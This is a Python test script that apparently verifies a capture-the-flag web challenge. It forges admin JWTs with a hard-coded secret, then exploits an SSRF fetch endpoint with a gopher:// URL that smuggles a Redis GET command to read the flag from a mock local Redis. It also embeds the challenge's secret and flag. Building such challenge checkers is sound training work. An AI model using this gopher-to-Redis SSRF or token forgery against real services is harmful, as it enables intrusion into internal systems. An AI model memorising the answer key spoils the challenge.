import os
import sys
import socket
import threading
import http.server
import urllib.request
import urllib.parse
import time

ROOT = r"D:\2026极客web出题\git泄露打redis"
SECRET = "Syc_g1t_hist0ry_2026"
FLAG = "SYC{y0u_g0t_7h3_c0rr3c7_4n5w3r}"
REDIS_PORT = 16379
HTTP_PORT = 18002
WEB_PORT = 18001

os.environ["JWT_SECRET"] = SECRET
sys.path.insert(0, ROOT)

import jwt
from werkzeug.serving import make_server
import app as target


class MiniRedis(threading.Thread):
    daemon = True

    def run(self):
        srv = socket.socket()
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.bind(("127.0.0.1", REDIS_PORT))
        srv.listen(5)
        while True:
            c, _ = srv.accept()
            try:
                data = c.recv(4096)
                out = b""
                if b"GET" in data and b"flag" in data:
                    out = b"$" + str(len(FLAG)).encode() + b"\r\n" + FLAG.encode() + b"\r\n"
                elif b"PING" in data:
                    out = b"+PONG\r\n"
                c.sendall(out)
            except Exception:
                pass
            finally:
                c.close()


class Handler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        body = b"hello from local resource server\n"
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *a):
        pass


class LocalHTTP(threading.Thread):
    daemon = True

    def run(self):
        srv = http.server.HTTPServer(("127.0.0.1", HTTP_PORT), Handler)
        srv.serve_forever()


def get(path, token):
    req = urllib.request.Request(
        "http://127.0.0.1:%d%s" % (WEB_PORT, path),
        headers={"Authorization": "Bearer " + token},
    )
    try:
        r = urllib.request.urlopen(req, timeout=6)
        return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


MiniRedis().start()
LocalHTTP().start()
web = make_server("127.0.0.1", WEB_PORT, target.app)
threading.Thread(target=web.serve_forever, daemon=True).start()
time.sleep(1.0)

root_token = jwt.encode({"role": "root", "sub": "admin"}, SECRET, algorithm="HS256")
user_token = jwt.encode({"role": "user", "sub": "u"}, SECRET, algorithm="HS256")

results = []

c, b = get("/admin", root_token)
page_hits = b.lower().count("gopher")
results.append(("GET /admin (root) -> %s, page contains 'gopher': %d" % (c, page_hits), c == 200 and page_hits == 0))
results.append(("GET /admin (user token) -> %s %s" % (c, ""), get("/admin", user_token)[0] == 403))

c, b = get("/admin/fetch?url=" + urllib.parse.quote("http://127.0.0.1:%d/hello.txt" % HTTP_PORT, safe=""), root_token)
results.append(("GET /admin/fetch http://... -> %s body=%r" % (c, b[:40]), c == 200 and "hello from local resource" in b))

c, b = get("/admin/fetch?url=" + urllib.parse.quote("https://example.com/", safe=""), root_token)
ok = (c == 200 and "example" in b.lower()) or (c == 502)
results.append(("GET /admin/fetch https://example.com -> %s (network dependent)" % c, ok))

c, b = get("/admin/fetch?url=" + urllib.parse.quote("ftp://127.0.0.1/x", safe=""), root_token)
results.append(("GET /admin/fetch ftp://... -> %s body=%r" % (c, b.strip()), c == 400 and b.strip() == "unsupported resource"))

cmd = "*2\r\n$3\r\nGET\r\n$4\r\nflag\r\n"
gopher = "gopher://127.0.0.1:%d/_%s" % (REDIS_PORT, urllib.parse.quote(cmd, safe=""))
c, b = get("/admin/fetch?url=" + urllib.parse.quote(gopher, safe=""), root_token)
ok = c == 200 and "SYC{" in b
results.append(("GET /admin/fetch gopher://127.0.0.1:%d/_GET flag -> %s body=%r" % (REDIS_PORT, c, b[:60]), ok))

print("=" * 70)
for line, ok in results:
    print(("[PASS] " if ok else "[FAIL] ") + line)
print("=" * 70)
print("ALL PASS" if all(ok for _, ok in results) else "SOME FAILED")
